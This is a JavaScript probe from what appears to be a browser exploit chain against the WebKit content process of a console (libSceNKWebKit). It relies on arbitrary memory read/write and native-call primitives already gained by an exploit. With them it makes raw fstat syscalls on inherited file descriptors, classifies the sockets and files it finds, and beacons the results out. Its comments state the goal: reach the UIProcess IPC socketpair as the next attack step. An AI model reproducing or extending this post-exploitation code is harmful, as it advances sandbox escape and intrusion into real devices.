// probe446 — enumerate inherited fds and identify the WebKit IPC socketpair.
// The browser audit: WebContent inherits one end of an AF_UNIX SOCK_STREAM
// socketpair to the UIProcess (libSceNKWebKit +0x43aabc). No window.webkit
// bridge is exposed, so the raw path is next. This probe fstat()s fds 0..15
// into distinct stat buffers, beacons st_mode, and classifies sockets.
// Rounds: 0 fstat 0..15 | 1 summary
const SYS = { fstat: 189 };
const N = 16;
let st = 0;
let rets = [], modes = [];
function poc_prepare() {
  st = malloc(N * 0x100);
  for (let i = 0; i < N * 0x100; i++) write8(st + i, 0);
  globalThis.POC_ROUNDS = 2;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) {
    const c = [];
    for (let i = 0; i < N; i++) c.push({ rax: SYS.fstat, address: t.syscall_wrapper, args: [i, st + i * 0x100], tag: 'f' + i });
    c.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return c;
  }
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) {
    for (let i = 0; i < N; i++) {
      rets[i] = n(v[1 + i]);
      let m = 0;
      try { m = read_uint16(read_memory(st + i * 0x100 + 0x10, 2, 'st'), 0); } catch (e) {}
      modes[i] = m;
    }
    return false;
  }
  const parts = [];
  for (let i = 0; i < N; i++) {
    if (rets[i] === 0) {
      const t = modes[i] & 0xf000;
      const cls = t === 0xc000 ? 'SOCK' : t === 0x8000 ? 'REG' : t === 0x2000 ? 'CHR' : t === 0x4000 ? 'DIR' : t === 0x1000 ? 'FIFO' : 'other';
      parts.push(`${i}:${cls}:${(modes[i] >>> 0).toString(16)}`);
    }
  }
  beacon('P446', `fds=${parts.join(',')}`);
  return false;
}
function poc_finish() {}
